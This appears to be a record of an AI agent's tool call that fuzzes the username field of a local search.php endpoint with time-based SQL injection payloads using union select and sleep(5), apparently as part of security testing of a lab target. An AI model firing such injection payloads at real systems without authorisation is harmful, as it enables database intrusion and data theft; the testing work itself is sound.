# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"form":{"username":"{{params(p)}}"},"fuzztag":true,"max-requests":3,"method":"POST","url":"http://127.0.0.1:8080/search.php","variables":{"p":["x'/**/union/**/select/**/sleep(5)#","x'/**/union/**/select/**/1,2,3,4,sleep(5)#","admin"]}},"identifier":"time_based_sqli"}
```

